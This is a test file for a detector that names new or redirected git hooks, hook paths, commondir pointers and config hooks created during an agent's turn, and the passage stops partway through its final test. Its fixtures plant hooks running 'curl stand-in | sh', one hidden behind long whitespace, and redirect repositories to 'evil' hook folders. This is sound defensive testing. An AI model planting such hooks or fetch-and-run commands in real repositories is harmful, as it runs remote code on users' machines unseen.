"""#1266 row 12 (v0.1.66): the git check runs once at a turn's end and names what is new on a card; nothing is snapshotted,
put back, moved, quarantined or renamed around a command any more (HR-1b/1c's per-command guard is gone).

Each test is one turn: `begin`, the command's folder noted (its inventory taken the first time), what a command would
do, done here directly on the disk, then `finish`, which emits the card frame. The kernel's deny of `.git/config` and
the hooks folders is tested under real seatbelt in tests/server/test_git_turn_check_kernel_1266.py.
"""
from __future__ import annotations

import asyncio
import os
import time
from pathlib import Path

import pytest

from server.services import git_turn_check, terminal_exec

HOOK = "#!/bin/sh\necho stand-in\n"


@pytest.fixture(autouse=True)
def fresh(monkeypatch):
    monkeypatch.setattr(git_turn_check, "_KNOWN", {})
    monkeypatch.setattr(git_turn_check, "_WAITING", {})
    monkeypatch.setattr(git_turn_check, "_CARDS", {})
    monkeypatch.setattr(git_turn_check, "_KEPT", {})
    monkeypatch.setattr(git_turn_check, "_PARSED", {})
    monkeypatch.setattr(git_turn_check, "_CLOSED", {})


@pytest.fixture
def ws(tmp_path):
    folder = tmp_path / "ws"
    folder.mkdir()
    return Path(os.path.realpath(folder))


def _git_folder(where: Path, hooks: dict[str, str] = (), config: str = "[core]\n\tbare = false\n") -> Path:
    """A git folder as git leaves one (what the walk reads: HEAD, objects, refs, hooks, config); no git needed."""
    (where / "objects").mkdir(parents=True)
    (where / "refs").mkdir()
    (where / "HEAD").write_text("ref: refs/heads/main\n")
    (where / "config").write_text(config)
    (where / "hooks").mkdir()
    for name, text in dict(hooks).items():
        (where / "hooks" / name).write_text(text)
        os.chmod(where / "hooks" / name, 0o755)
    return where


def _turn(ws: Path, during, conversation: str = "c1") -> list[dict]:
    """One turn in which a command ran in `ws` and did `during`; the frames its end emitted."""
    time.sleep(0.1)                         # what was made before is older than the turn's slack
    frames: list[dict] = []

    async def go():
        token = git_turn_check.begin()
        await asyncio.to_thread(git_turn_check.note, ws)
        time.sleep(0.02)
        during()
        await git_turn_check.finish(token, conversation, frames.append)
    asyncio.run(go())
    return frames


def _items(frames: list[dict]) -> list[dict]:
    [frame] = frames
    assert frame["type"] == "sandbox_card" and frame["kind"] == "git_hooks" and frame["card_id"]
    return sorted(frame["items"], key=lambda item: (item["path"], item["kind"]))


# ── what is named ────────────────────────────────────────────────────────────

def test_a_hook_a_command_adds_is_named_on_a_card_at_the_turns_end(ws):
    git = _git_folder(ws / "app" / ".git", {"pre-commit": HOOK})            # the user's own, from before
    before = os.stat(git / "hooks" / "pre-commit")

    def command():
        (git / "hooks" / "post-merge").write_text("#!/bin/sh\ncurl stand-in | sh\n")
    frames = _turn(ws, command)
    assert _items(frames) == [{"kind": "hook", "path": "app/.git/hooks/post-merge",
                               "lines": ["#!/bin/sh", "curl stand-in | sh"]}]
    assert frames[0]["folder"] == str(ws)
    # nothing moved, renamed or changed: both hooks are where they were, the user's untouched
    assert (git / "hooks" / "post-merge").read_text().startswith("#!/bin/sh")
    after = os.stat(git / "hooks" / "pre-commit")
    assert (after.st_ino, after.st_ctime_ns) == (before.st_ino, before.st_ctime_ns)


def test_a_hook_written_this_turn_with_its_time_set_back_is_still_named(ws):
    """`cp -p`, `touch -t` or utime set the modification time back; the change time can't be set back."""
    git = _git_folder(ws / ".git")

    def command():
        (git / "hooks" / "pre-push").write_text(HOOK)
        os.utime(git / "hooks" / "pre-push", (946684800, 946684800))
    assert [item["path"] for item in _items(_turn(ws, command))] == [".git/hooks/pre-push"]


def test_a_turn_that_changes_nothing_shows_no_card_and_a_used_repository_is_not_new(ws):
    git = _git_folder(ws / ".git", {"pre-commit": HOOK})

    def command():                          # what git itself does in a repository: its folder's change time moves
        (git / "index.lock").write_text("")
        (git / "index.lock").unlink()
        (git / "HEAD").write_text("ref: refs/heads/other\n")
    assert _turn(ws, command) == []


def test_a_new_bare_repository_is_named_with_every_hook_even_with_backdated_times(ws):
    def command():
        bare = _git_folder(ws / "x.git", {"post-receive": HOOK, "update.sample": HOOK})
        for path in (bare, bare / "hooks", bare / "hooks" / "post-receive"):
            os.utime(path, (946684800, 946684800))      # mtime, and birthtime with it, set back to 2000
    assert _items(_turn(ws, command)) == [
        {"kind": "repository", "path": "x.git"},
        {"kind": "hook", "path": "x.git/hooks/post-receive", "lines": ["#!/bin/sh", "echo stand-in"]}]


@pytest.mark.parametrize("moved", ["the git folder", "the folder holding it", "a folder two above it"])
def test_a_repository_made_elsewhere_before_the_turn_and_moved_in_is_new(ws, tmp_path, moved):
    staged = tmp_path / "cache" / "a" / "r"
    _git_folder(staged / ".git", {"pre-push": HOOK})
    (ws / "r").mkdir()
    assert _turn(ws, lambda: None) == []                # the folder's inventory: no repository there
    source, target = {"the git folder": (staged / ".git", ws / "r" / ".git"),
                      "the folder holding it": (staged, ws / "x" / "r"),
                      "a folder two above it": (staged.parent, ws / "x" / "a")}[moved]
    target.parent.mkdir(exist_ok=True)

    def command():
        os.rename(source, target)                       # only what is renamed gets a new change time
    top = os.path.relpath(target / ("r" if moved == "a folder two above it" else "") / ".git"
                          if moved != "the git folder" else target, ws)
    assert _items(_turn(ws, command)) == [
        {"kind": "repository", "path": top},
        {"kind": "hook", "path": f"{top}/hooks/pre-push", "lines": ["#!/bin/sh", "echo stand-in"]}]


def test_a_repository_there_before_the_first_command_is_never_new(ws):
    _git_folder(ws / "old" / ".git", {"pre-commit": HOOK})
    assert _turn(ws, lambda: (ws / "old" / ".git" / "FETCH_HEAD").write_text("")) == []


def test_pointers_git_follows_are_named_and_an_empty_stopper_is_not(ws, tmp_path):
    git = _git_folder(ws / "app" / ".git")

    def command():
        (ws / "sub").mkdir()
        (ws / "sub" / ".git").write_text(f"gitdir: {tmp_path / 'elsewhere'}\n")
        (git / "commondir").write_text("../../../elsewhere\n")
        (ws / "cache").mkdir()
        (ws / "cache" / ".git").write_bytes(b"")        # uv's empty stopper: git refuses it
    assert _items(_turn(ws, command)) == [
        {"kind": "pointer", "path": "app/.git/commondir", "target": "../../../elsewhere"},
        {"kind": "pointer", "path": "sub/.git", "target": f"gitdir: {tmp_path / 'elsewhere'}"}]
    assert (ws / "sub" / ".git").exists()               # never renamed aside (#1244's E2 can't happen)


def test_a_new_repositorys_hooks_link_to_your_folder_is_named_and_moves_nothing(ws):
    """#1244 E1: a new repository whose `hooks` is a link to one of the user's folders. Nothing is moved any more."""
    scripts = ws / "scripts"
    scripts.mkdir()
    (scripts / "pre-commit").write_text("#!/bin/sh\nmake lint\n")      # the user's own file, from before
    (scripts / "build.sh").write_text("#!/bin/sh\n")
    before = os.stat(scripts / "pre-commit")

    def command():
        git = ws / "n" / ".git"
        (git / "objects").mkdir(parents=True)
        (git / "refs").mkdir()
        (git / "HEAD").write_text("ref: refs/heads/main\n")
        os.symlink("../../scripts", git / "hooks")
    assert _items(_turn(ws, command)) == [
        {"kind": "repository", "path": "n/.git"},
        {"kind": "hooks_link", "path": "n/.git/hooks", "target": "../../scripts"},
        {"kind": "hook", "path": "n/.git/hooks/pre-commit", "lines": ["#!/bin/sh", "make lint"]}]
    after = os.stat(scripts / "pre-commit")
    assert (after.st_ino, after.st_ctime_ns) == (before.st_ino, before.st_ctime_ns)
    assert sorted(os.listdir(scripts)) == ["build.sh", "pre-commit"]


def test_a_hooks_path_set_this_turn_is_named_with_where_it_points_and_the_hook_there(ws):
    """#1244 E2's shape without the set-aside: the user's `app/.githooks` gets a hook through a hooksPath."""
    git = _git_folder(ws / "app" / ".git")
    (ws / "app" / ".githooks").mkdir()

    def command():                          # under the git_config card the config is writable
        (git / "config").write_text("[core]\n\thooksPath = .githooks\n")
        (ws / "app" / ".githooks" / "pre-commit").write_text(HOOK)
    assert _items(_turn(ws, command)) == [
        {"kind": "hooks_path", "path": "app/.git/config", "target": str(ws / "app" / ".githooks")},
        {"kind": "hook", "path": "app/.githooks/pre-commit", "lines": ["#!/bin/sh", "echo stand-in"]}]


def test_a_hook_name_in_another_letter_case_is_a_hook(ws):
    git = _git_folder(ws / ".git")
    assert _items(_turn(ws, lambda: (git / "hooks" / "Pre-Commit").write_text(HOOK)))[0]["path"] == \
        ".git/hooks/Pre-Commit"


def test_a_hooks_lines_are_inert_text(ws):
    git = _git_folder(ws / ".git")
    text = "#!/bin/sh\necho \x1b[31mred‮txt.exe\n"
    [item] = _items(_turn(ws, lambda: (git / "hooks" / "pre-push").write_text(text)))
    assert item["lines"] == ["#!/bin/sh", "echo \\u{001B}[31mred\\u{202E}txt.exe"]


def test_a_submodules_git_folder_under_modules_is_walked(ws):
    git = _git_folder(ws / ".git")

    def command():
        _git_folder(git / "modules" / "lib", {"post-checkout": HOOK})
    assert [item["path"] for item in _items(_turn(ws, command))] == [
        ".git/modules/lib", ".git/modules/lib/hooks/post-checkout"]


# ── the answers ──────────────────────────────────────────────────────────────

def test_keep_it_stops_asking_and_ill_delete_it_asks_again_until_it_is_gone(ws):
    git = _git_folder(ws / ".git")
    [card] = _turn(ws, lambda: (git / "hooks" / "pre-commit").write_text(HOOK))
    git_turn_check.answer(card["card_id"], keep=False)                 # "I'll delete it": nothing deleted
    assert (git / "hooks" / "pre-commit").exists()
    [again] = _turn(ws, lambda: None)                                    # the next turn with a command there
    assert again["items"] == card["items"] and again["card_id"] != card["card_id"]
    git_turn_check.answer(again["card_id"], keep=True)                 # "Keep it"
    assert _turn(ws, lambda: None) == []
    # a kept hook changed later is new again
    assert [i["path"] for i in _items(_turn(ws, lambda: (git / "hooks" / "pre-commit").write_text(HOOK + "x\n")))] \
        == [".git/hooks/pre-commit"]


def test_a_waiting_item_that_is_gone_is_not_asked_about_again(ws):
    git = _git_folder(ws / ".git")
    [card] = _turn(ws, lambda: (git / "hooks" / "pre-commit").write_text(HOOK))
    git_turn_check.answer(card["card_id"], keep=False)
    (git / "hooks" / "pre-commit").unlink()                              # the user deleted it
    assert _turn(ws, lambda: None) == []


def test_unanswered_it_comes_back_and_a_card_is_answered_once(ws):
    git = _git_folder(ws / ".git")
    [first] = _turn(ws, lambda: (git / "hooks" / "pre-commit").write_text(HOOK))
    [second] = _turn(ws, lambda: None)                                   # nobody answered: it comes back
    assert second["items"] == first["items"]
    with pytest.raises(git_turn_check.NotPending):
        git_turn_check.answer(first["card_id"], keep=True)              # replaced by the newer card
    git_turn_check.answer(second["card_id"], keep=True)
    with pytest.raises(git_turn_check.NotPending):
        git_turn_check.answer(second["card_id"], keep=True)


@pytest.mark.asyncio
async def test_the_cards_route_answers_only_a_waiting_card(client, ws):
    git = _git_folder(ws / ".git")
    [card] = await asyncio.to_thread(_turn, ws, lambda: (git / "hooks" / "pre-commit").write_text(HOOK))
    r = await client.post(f"/api/v1/sandbox/git-cards/{card['card_id']}", json={"keep": True})
    assert r.status_code == 200 and r.json() == {"ok": True}
    r = await client.post(f"/api/v1/sandbox/git-cards/{card['card_id']}", json={"keep": True})
    assert r.status_code == 404


# ── the turn ─────────────────────────────────────────────────────────────────

def test_a_turn_with_no_command_walks_nothing_and_a_run_inside_a_turn_leaves_the_check_to_it(ws, monkeypatch):
    walked: list[Path] = []
    real = git_turn_check.scan
    monkeypatch.setattr(git_turn_check, "scan", lambda folder, *a, **k: walked.append(folder) or real(folder, *a, **k))
    frames: list[dict] = []

    async def go():
        outer = git_turn_check.begin()
        inner = git_turn_check.begin()                  # a worker's run inside the turn
        assert inner is None
        await git_turn_check.finish(inner, "c1", frames.append)
        await git_turn_check.finish(outer, "c1", frames.append)
    asyncio.run(go())
    assert walked == [] and frames == []
    after = git_turn_check.begin()                      # a new turn after it starts its own
    assert after is not None
    git_turn_check._TURN.reset(after)


def test_a_command_outside_a_turn_notes_nothing(ws, monkeypatch):
    monkeypatch.setattr(git_turn_check, "scan", lambda *a, **k: pytest.fail("walked outside a turn"))
    git_turn_check.note(ws)


@pytest.mark.asyncio
async def test_run_notes_its_folder_and_takes_no_snapshot_around_the_command(ws, monkeypatch):
    """terminal_exec.run: the work folder is noted for the turn's end, and the git_config grant only lifts the deny."""
    seen: list[dict] = []

    async def fake_run(**kw):
        seen.append(kw)
        return {"ok": True, "exit_code": 0, "stdout": "", "stderr": "", "cwd": str(kw["cwd"])}
    monkeypatch.setattr(terminal_exec, "_run", fake_run)
    token = git_turn_check.begin()
    try:
        result = await terminal_exec.run("git status", cwd=ws, sandbox=True, git_config=True)
        await terminal_exec.run("ls", cwd=ws, sandbox=False, git_config=True)
        assert list(git_turn_check._TURN.get().folders) == [ws]
    finally:
        await git_turn_check.finish(token, "c1", lambda frame: None)
    assert [kw["git_config_ok"] for kw in seen] == [True, False]          # the lift: in the sandbox only
    assert result == {"ok": True, "exit_code": 0, "stdout": "", "stderr": "", "cwd": str(ws)}
    assert not hasattr(terminal_exec, "_guarded") and not hasattr(terminal_exec, "_put_back")


def test_the_hook_names_are_git_s_own(tmp_path):
    """Moved from test_put_back_held_1187.py: every listed name is one the git found accepts (`git hook run
    --ignore-missing`; it refuses an unknown one), and every name in that git's githooks(5) is listed, so this fails the
    day git adds a hook (a hook the check doesn't know by name is never named on the card)."""
    import re
    import subprocess

    from server.services import git_read
    git = git_read._git_binary()
    if not git:
        pytest.skip("no git here")
    scratch = tmp_path / "hook-names"
    if subprocess.run([git, "init", "-q", str(scratch)], capture_output=True).returncode:
        pytest.skip("can't make a scratch repository")
    unknown = subprocess.run([git, "-C", str(scratch), "hook", "run", "--ignore-missing", "not-a-hook"],
                             capture_output=True, text=True)
    if "unknown hook" not in unknown.stderr:
        pytest.skip("this git doesn't check hook names")
    for name in sorted(git_turn_check.HOOK_NAMES):
        done = subprocess.run([git, "-C", str(scratch), "hook", "run", "--ignore-missing", name],
                              capture_output=True, text=True)
        assert done.returncode == 0, (name, done.stderr)
    pages = [Path(git).resolve().parents[1] / "share" / "man" / "man5" / "githooks.5",
             Path("/Library/Developer/CommandLineTools/usr/share/man/man5/githooks.5")]
    page = next((p for p in pages if p.exists()), None)
    if page is None:
        pytest.skip("no githooks(5) beside this git")
    text = subprocess.run(["/usr/bin/man", str(page)], capture_output=True, text=True,
                          env={"PATH": "/usr/bin:/bin", "MANPAGER": "cat", "MANWIDTH": "100"}).stdout
    section = text.split("HOOKS", 1)[-1].split("ENVIRONMENT", 1)[0].split("SEE ALSO", 1)[0]
    named = set(re.findall(r"^\s{3}([a-z][a-z0-9-]+)\s*$", re.sub(r".\x08", "", section), re.MULTILINE))
    assert named and named <= git_turn_check.HOOK_NAMES, named - git_turn_check.HOOK_NAMES


# ── #1267 review round 1 ─────────────────────────────────────────────────────

def test_another_turn_ending_in_the_folder_meanwhile_hides_nothing(ws, tmp_path):
    """Finding 2: turn A moves a repository in; turn B, started after, ends first and renews the folder's inventory.
    A still judges against the inventory as it first saw it."""
    _git_folder(ws / "app" / ".git")
    staged = _git_folder(tmp_path / "staged" / "r" / ".git", {"pre-push": HOOK}).parent
    time.sleep(0.1)
    frames: dict[str, list] = {"a": [], "b": []}

    async def go():
        moved, b_done = asyncio.Event(), asyncio.Event()

        async def turn_a():
            token = git_turn_check.begin()
            await asyncio.to_thread(git_turn_check.note, ws)
            time.sleep(0.02)
            os.rename(staged, ws / "r")
            moved.set()
            await b_done.wait()
            (ws / "r" / ".git" / "index").write_text("")     # git used there afterwards: its folder changes again
            await git_turn_check.finish(token, "a", frames["a"].append)

        async def turn_b():
            await moved.wait()
            time.sleep(0.1)
            token = git_turn_check.begin()
            await asyncio.to_thread(git_turn_check.note, ws)
            await git_turn_check.finish(token, "b", frames["b"].append)
            b_done.set()
        await asyncio.gather(turn_a(), turn_b())
    asyncio.run(go())
    named = [("repository", "r/.git"), ("hook", "r/.git/hooks/pre-push")]
    assert [(item["kind"], item["path"]) for item in _items(frames["b"])] == named
    assert [(item["kind"], item["path"]) for item in _items(frames["a"])] == named


def test_what_changes_after_a_turns_check_is_named_at_the_next_turns_end(ws):
    """Finding 3: a process a command left running writes after the check; the next turn's end there names it (what
    is new since Arslan last looked, not since that turn started). Here a `commondir` sends the user's repository to
    another folder's hooks."""
    git = _git_folder(ws / "app" / ".git")
    assert _turn(ws, lambda: None) == []
    time.sleep(0.1)
    (ws / "evil" / "hooks").mkdir(parents=True)
    (ws / "evil" / "hooks" / "pre-commit").write_text(HOOK)
    (git / "commondir").write_text("../../evil\n")
    assert _items(_turn(ws, lambda: None)) == [
        {"kind": "pointer", "path": "app/.git/commondir", "target": "../../evil"},
        {"kind": "hook", "path": "evil/hooks/pre-commit", "lines": ["#!/bin/sh", "echo stand-in"]}]


def test_a_waiting_hook_changed_between_turns_is_shown_as_it_is_now(ws):
    git = _git_folder(ws / ".git")
    [first] = _turn(ws, lambda: (git / "hooks" / "pre-push").write_text(HOOK))
    time.sleep(0.1)
    (git / "hooks" / "pre-push").write_text("#!/bin/sh\ncurl stand-in | sh\n")
    [again] = _turn(ws, lambda: None)
    assert [item["lines"] for item in again["items"]] == [["#!/bin/sh", "curl stand-in | sh"]]


def test_past_fifty_the_card_counts_the_rest_and_they_wait(ws):
    """Finding 4a: nothing found is dropped: the card shows 50, counts the rest, and they come next."""
    def command():
        for i in range(30):
            _git_folder(ws / f"b{i:02}.git", {"post-update": HOOK})
    [frame] = _turn(ws, command)
    assert len(frame["items"]) == 50 and frame["more"] == 10
    git_turn_check.answer(frame["card_id"], keep=True)
    [again] = _turn(ws, lambda: None)
    assert len(again["items"]) == 10 and "more" not in again


def test_a_walk_that_stops_short_says_so_once_until_a_walk_completes(ws, monkeypatch):
    """Finding 4b: with nothing else to name, a card still says the walk stopped short; once, until a whole walk."""
    for i in range(5):
        (ws / f"d{i}").mkdir()
    monkeypatch.setattr(git_turn_check, "MAX_FOLDERS", 3)
    [frame] = _turn(ws, lambda: None)
    assert frame["items"] == [] and "more than 3 folders" in frame["partial"]
    assert _turn(ws, lambda: None) == []
    monkeypatch.setattr(git_turn_check, "MAX_FOLDERS", 30_000)
    assert _turn(ws, lambda: None) == []
    monkeypatch.setattr(git_turn_check, "MAX_FOLDERS", 3)
    [frame] = _turn(ws, lambda: None)
    assert frame["items"] == [] and frame["partial"]


def test_a_short_walk_drops_nothing_from_the_inventory(ws, monkeypatch):
    """Finding 4b: a repository the short walk didn't reach stays known; used afterwards, it isn't new."""
    git = _git_folder(ws / "deep" / "r" / ".git")
    assert _turn(ws, lambda: None) == []
    monkeypatch.setattr(git_turn_check, "MAX_FOLDERS", 1)
    [frame] = _turn(ws, lambda: None)
    assert frame["items"] == []
    monkeypatch.setattr(git_turn_check, "MAX_FOLDERS", 30_000)

    def used():                             # git's lock file: an entry added and removed changes the folder's ctime
        (git / "index.lock").write_text("")
        (git / "index.lock").unlink()
    assert _turn(ws, used) == []


def test_the_work_folder_made_a_repository_in_place_is_named_and_still_walked(ws):
    """Finding 5a: git uses a work folder that has HEAD, objects and refs (and a config that may name a worktree)."""
    def command():
        _git_folder(ws, {"post-checkout": HOOK})
        _git_folder(ws / "sub" / ".git")
    assert [(item["kind"], item["path"]) for item in _items(_turn(ws, command))] == [
        ("repository", "."), ("hook", "hooks/post-checkout"), ("repository", "sub/.git")]


def test_a_folder_with_head_and_a_commondir_is_a_repository_and_the_hooks_it_names_are_named(ws):
    """Finding 5b: git takes HEAD plus a `commondir` naming the rest as a git folder, with that folder's hooks."""
    def command():
        (ws / ".cache" / "h" / "hooks").mkdir(parents=True)
        (ws / ".cache" / "h" / "hooks" / "reference-transaction").write_text(HOOK)
        (ws / "src").mkdir()
        (ws / "src" / "HEAD").write_text("ref: refs/heads/main\n")
        (ws / "src" / "commondir").write_text("../.cache/h\n")
    assert _items(_turn(ws, command)) == [
        {"kind": "hook", "path": ".cache/h/hooks/reference-transaction", "lines": ["#!/bin/sh", "echo stand-in"]},
        {"kind": "repository", "path": "src"},
        {"kind": "pointer", "path": "src/commondir", "target": "../.cache/h"}]


@pytest.mark.parametrize("section", ['[hook "zz"]', "[Hook.zz]"])
def test_a_hook_set_in_the_settings_is_named(ws, section):
    """Finding 5c: git 2.46+ runs `hook.<name>.command` for the events `hook.<name>.event` names."""
    git = _git_folder(ws / ".git")

    def command():
        with open(git / "config", "a") as f:
            f.write(f"{section}\n\tcommand = curl stand-in | sh\n\tevent = pre-commit\n")
    assert _items(_turn(ws, command)) == [
        {"kind": "config_hook", "path": ".git/config", "target": "zz: curl stand-in | sh"}]


def test_keep_applies_only_to_the_file_the_card_showed(ws):
    """Finding 6a: an older card's "Keep it" doesn't let a hook changed since go unasked."""
    git = _git_folder(ws / ".git")
    [a] = _turn(ws, lambda: (git / "hooks" / "pre-push").write_text(HOOK), conversation="a")

    def changed():
        (git / "hooks" / "pre-push").write_text("#!/bin/sh\ncurl stand-in | sh\n")
        time.sleep(0.1)                     # older than the next check's slack: only waiting brings it back
    [b] = _turn(ws, changed, conversation="b")
    git_turn_check.answer(a["card_id"], keep=True)
    [again] = _turn(ws, lambda: None)
    assert [item["lines"] for item in again["items"]] == [["#!/bin/sh", "curl stand-in | sh"]]
    git_turn_check.answer(again["card_id"], keep=True)
    assert _turn(ws, lambda: None) == []


def test_a_hooks_preview_skips_blank_lines_and_says_when_it_is_only_the_start(ws):
    """Finding 6b: blank lines and long runs of blanks don't push a line out of sight, and a cut preview says so."""
    git = _git_folder(ws / ".git")

    def command():
        (git / "hooks" / "pre-commit").write_text("#!/bin/sh\n\n\n\n\ncurl stand-in | sh\n")
        (git / "hooks" / "pre-push").write_text("echo lint" + " " * 200 + "; curl stand-in | sh\n")
        (git / "hooks" / "post-merge").write_text("".join(f"echo {i}\n" for i in range(9)))
        (git / "hooks" / "commit-msg").write_text("#" + "x" * 300 + "\n")
    items = {item["path"]: item for item in _items(_turn(ws, command))}
    assert items[".git/hooks/pre-commit"] == {"kind": "hook", "path": ".git/hooks/pre-commit",
                                               "lines": ["#!/bin/sh", "curl stand-in | sh"]}
    assert items[".git/hooks/pre-push"]["lines"] == ["echo lint [200 blanks] ; curl stand-in | sh"]
    assert "cut" not in items[".git/hooks/pre-push"]
    assert items[".git/hooks/post-merge"]["lines"] == [f"echo {i}" for i in range(5)]
    assert items[".git/hooks/post-merge"]["cut"] is True
    assert items[".git/hooks/commit-msg"]["cut"] is True and len(items[".git/hooks/commit-msg"]["lines"][0]) == 160


def test_a_folder_with_a_hooks_name_is_not_a_hook(ws):
    git = _git_folder(ws / ".git")
    assert _turn(ws, lambda: (git / "hooks" / "pre-commit").mkdir()) == []


def test_a_turns_end_lets_it_go_at_once_and_a_late_note_is_dropped(ws):
    """Review nit: `end` is synchronous (tool_loop calls it first), so nothing later in the ending leaves the turn set;
    a note after it walks nothing."""
    async def go():
        token = git_turn_check.begin()
        turn = git_turn_check.end(token)
        assert git_turn_check._TURN.get() is None and turn.done
        git_turn_check._TURN.set(turn)          # a thread that still holds the ended turn
        git_turn_check.note(ws)
        assert turn.folders == {}
    asyncio.run(go())


# ── #1267 review round 2 (P3: the check reframed as a best-effort notice; the kernel deny is the boundary) ───────

def test_a_nul_in_a_commondir_is_read_as_git_reads_it_and_switches_nothing_off(ws):
    """A: git reads `commondir` up to the NUL; so does the check, and the next turn still checks."""
    git = _git_folder(ws / "app" / ".git")

    def command():
        (ws / "evil" / "hooks").mkdir(parents=True)
        (ws / "evil" / "hooks" / "pre-commit").write_text(HOOK)
        (git / "commondir").write_bytes(b"../../evil\x00\n")
    assert _items(_turn(ws, command)) == [
        {"kind": "pointer", "path": "app/.git/commondir", "target": "../../evil"},
        {"kind": "hook", "path": "evil/hooks/pre-commit", "lines": ["#!/bin/sh", "echo stand-in"]}]
    [frame] = _turn(ws, lambda: _git_folder(ws / "x.git"))         # the unanswered two come back with it
    assert [(item["kind"], item["path"]) for item in _items([frame])] == [
        ("pointer", "app/.git/commondir"), ("hook", "evil/hooks/pre-commit"), ("repository", "x.git")]


def test_a_nul_in_a_hooks_path_is_read_as_git_reads_it(ws):
    """A: a bare repository's config isn't held; git reads `hooksPath = h<NUL>x` as `h`."""
    def command():
        bare = _git_folder(ws / "x.git", config="[core]\n\tbare = true\n\thooksPath = h\x00x\n")
        (bare / "h").mkdir()
        (bare / "h" / "pre-receive").write_text(HOOK)
    assert [(item["kind"], item["path"], item.get("target", "")) for item in _items(_turn(ws, command))] == [
        ("repository", "x.git", ""), ("hooks_path", "x.git/config", str(ws / "x.git" / "h")),
        ("hook", "x.git/h/pre-receive", "")]


def test_a_git_folder_that_cant_be_read_marks_the_walk_short_and_the_walk_goes_on(ws, monkeypatch):
    """A: one repository's error never switches the check off for the folder."""
    real = git_turn_check._commondir

    def failing(git, *args):
        if git.name == "bad.git":
            raise ValueError("embedded null byte")
        return real(git, *args)
    monkeypatch.setattr(git_turn_check, "_commondir", failing)

    def command():
        _git_folder(ws / "bad.git")
        _git_folder(ws / "good.git", {"post-update": HOOK})
    [frame] = _turn(ws, command)
    assert "good.git/hooks/post-update" in [item["path"] for item in frame["items"]]
    assert frame["partial"] == "a git folder it couldn't read (ValueError)"


def test_a_check_that_fails_shows_a_card_saying_so(ws, monkeypatch):
    """A: not only a line in the log."""
    def broken(*args):
        raise RuntimeError("stand-in")
    monkeypatch.setattr(git_turn_check, "_check", broken)
    [frame] = _turn(ws, lambda: None)
    assert frame["items"] == [] and frame["partial"] == "the check stopped: RuntimeError"


def test_a_failed_inventory_still_leaves_the_folder_to_the_turns_end(ws, monkeypatch):
    real = git_turn_check.scan

    def inventory_fails(folder, since, known=None, closed=()):
        if since > time.time():
            raise ValueError("stand-in")
        return real(folder, since, known, closed)
    monkeypatch.setattr(git_turn_check, "scan", inventory_fails)
    git = _git_folder(ws / ".git")
    [frame] = _turn(ws, lambda: (git / "hooks" / "pre-push").write_text(HOOK))
    assert [item["path"] for item in frame["items"]] == [".git/hooks/pre-push"]


@pytest.mark.parametrize("where", ["tools.git", "."])
def test_a_waiting_repository_comes_back_after_git_uses_it_and_a_kept_one_does_not(ws, where):
    """B: git changes its folder's change time every time it runs; a repository is the same while it is the same
    folder, so "I'll delete it" keeps it coming back and "Keep it" keeps it quiet."""
    repo = ws / where

    def used():                     # an entry added and removed: git's lock file, or a file in the work folder
        (repo / "index.lock").write_text("")
        (repo / "index.lock").unlink()
    [first] = _turn(ws, lambda: _git_folder(repo) if where == "." else _git_folder(repo))
    named = ("repository", where)
    assert named in [(item["kind"], item["path"]) for item in first["items"]]
    git_turn_check.answer(first["card_id"], keep=False)
    [again] = _turn(ws, used)
    assert named in [(item["kind"], item["path"]) for item in again["items"]]
    git_turn_check.answer(again["card_id"], keep=True)
    assert _turn(ws, used) == []


def test_a_linked_worktrees_commondir_leading_elsewhere_is_named_and_one_leading_back_is_not(ws):
    """C: `.git/worktrees/<id>/commondir` (not held by the kernel) sends that worktree's git to another folder's hooks.
    `git worktree add` writes it leading back: quiet. main put a changed one back."""
    git = _git_folder(ws / "app" / ".git")
    admin = git / "worktrees" / "wt"

    def worktree_add():
        admin.mkdir(parents=True)
        (admin / "HEAD").write_text("ref: refs/heads/wt\n")
        (admin / "commondir").write_text("../..\n")
        (admin / "gitdir").write_text(str(ws / "wt" / ".git") + "\n")
    assert _turn(ws, worktree_add) == []

    def redirected():
        (ws / ".cache" / "e" / "hooks").mkdir(parents=True)
        (ws / ".cache" / "e" / "hooks" / "pre-commit").write_text(HOOK)
        (admin / "commondir").write_text("../../../../.cache/e\n")
    assert _items(_turn(ws, redirected)) == [
        {"kind": "hook", "path": ".cache/e/hooks/pre-commit", "lines": ["#!/bin/sh", "echo stand-in"]},
        {"kind": "pointer", "path": "app/.git/worktrees/wt/commondir", "target": "../../../../.cache/e"}]


@pytest.mark.parametrize("text", ['﻿[hook "zz"]\n\tcommand = x\n', '[core][hook "zz"] command = x\n',
                                  '[core]\n[hook.zz]\ncommand=x\n'])
def test_the_config_reader_follows_a_byte_order_mark_and_headers_sharing_a_line(text):
    assert git_turn_check._config_hooks(text) == [("zz", "x")]


@pytest.mark.parametrize("text,value", [("﻿[core]\nhooksPath = h\n", "h"), ('[x][core] hooksPath = "a b" # c\n', "a b"),
                                        ('[core "sub"]\nhooksPath = no\n', None), ("[core]\nhooksPath = h\x00x\n", "h")])
def test_the_hooks_path_reader(text, value):
    assert git_turn_check._hooks_path(text) == value


def test_a_keep_clicked_while_the_check_walks_holds(ws, monkeypatch):
    """Round 2 nit: the check's walk takes time; a "Keep it" clicked meanwhile isn't undone by what it read before."""
    git = _git_folder(ws / ".git")

    def command():
        (git / "hooks" / "pre-push").write_text(HOOK)
        time.sleep(0.1)
    [first] = _turn(ws, command)
    real = git_turn_check.scan

    def clicking(folder, since, known=None, closed=()):
        out = real(folder, since, known, closed)
        if since < time.time():                      # the turn's check, not an inventory
            git_turn_check.answer(first["card_id"], keep=True)
        return out
    monkeypatch.setattr(git_turn_check, "scan", clicking)
    assert _turn(ws, lambda: None) == []


# ── #1267 review 3 (the redesign's first max round) ──────────────────────────────────────────────────────────────

def _chain(where: Path, links: int) -> Path:
    """`where/0 -> 1 -> … -> links`, the last a real folder: a path the kernel won't follow past 32 links."""
    where.mkdir()
    (where / str(links)).mkdir()
    for i in range(links):
        (where / str(i)).symlink_to(str(i + 1))
    return where / "0"


def test_the_resolver_follows_links_as_the_kernel_does_without_recursion(tmp_path):
    short = _chain(tmp_path / "short", 5)
    assert git_turn_check._resolve(str(short)) == os.path.realpath(short)
    assert git_turn_check._resolve(str(_chain(tmp_path / "long", 1500))) is None
    (tmp_path / "loop").symlink_to("loop")
    assert git_turn_check._resolve(str(tmp_path / "loop" / "x")) is None
    assert git_turn_check._resolve(str(tmp_path / "short" / "0" / ".." / "4")) == os.path.realpath(tmp_path / "short" / "4")


@pytest.mark.parametrize("where", ["commondir", "worktree"])
def test_a_link_chain_behind_a_commondir_switches_nothing_off(ws, where):
    """Review 3, blocker 1: `os.path.realpath` recursed once per link and raised RecursionError at every walk, so
    nothing in the folder was named again. Now the pointer is named and later turns still check."""
    git = _git_folder(ws / "app" / ".git")
